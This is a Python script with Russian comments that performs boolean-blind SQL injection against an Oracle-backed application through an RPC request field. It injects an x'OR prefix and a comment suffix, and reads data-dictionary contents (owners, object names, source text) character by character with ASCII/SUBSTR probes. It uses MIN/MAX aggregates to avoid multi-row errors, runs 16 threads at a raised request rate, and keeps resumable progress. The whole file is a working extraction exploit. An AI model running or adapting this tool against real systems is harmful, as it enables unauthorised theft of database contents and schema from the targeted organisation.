"""Обход словаря через агрегаты MIN/MAX (F-14).

Скалярный подзапрос по нескольким строкам падает с ORA-01427, поэтому
адрес строки строится через агрегат: MIN(...) всегда возвращает ровно
одно значение. Это позволяет читать значения полей словаря (владелец,
имя объекта, текст) так же, как обычные данные.

Чтение идёт посимвольно: `ASCII(SUBSTR(<адрес>,<позиция>))=<код>`.
Позиции читаются параллельно, состояние пишется в JSON после волны.

    python3 dict_walk.py targets.json [out.json]
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 16

COMMON = (
    [32] + list(range(97, 123)) + list(range(65, 91)) + list(range(48, 58)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 10, 9]
)
ORDER = COMMON + [c for c in range(32, 127) if c not in COMMON]


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def read_value(addr, maxlen, chars):
    """Читает строку по адресу; найденные коды дописываются в chars."""

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (addr, pos, code)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        for code in ORDER:
            res = probe(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(1, maxlen + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 4]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            print('   ', repr(text_of(chars)), flush=True)
    return text_of(chars)


def text_of(chars):
    return ''.join(chr(chars[p]) for p in sorted(chars))


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    with open(sys.argv[1], encoding='utf-8') as fh:
        targets = json.load(fh)
    out_path = sys.argv[2] if len(sys.argv) > 2 else None
    store = {}
    if out_path and os.path.exists(out_path):
        try:
            with open(out_path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}

    for name, spec in targets.items():
        addr = spec['addr']
        maxlen = spec.get('len', 40)
        print('== %s' % name, flush=True)
        print('   адрес: %s' % addr, flush=True)
        chars = {int(k): v for k, v in store.get(name, {}).get('chars', {}).items()}
        try:
            text = read_value(addr, maxlen, chars)
        except Exception as exc:  # noqa: BLE001
            text = 'ошибка: %s' % str(exc)[:70]
            chars = {}
        store[name] = {'addr': addr, 'chars': {str(k): v for k, v in chars.items()},
                       'text': text}
        if out_path:
            tmp = out_path + '.tmp'
            with open(tmp, 'w', encoding='utf-8') as fh:
                json.dump(store, fh, ensure_ascii=False, indent=1)
            os.replace(tmp, out_path)
        print('   => %r' % text, flush=True)

    if out_path:
        print('записано: %s' % out_path)


if __name__ == '__main__':
    main()
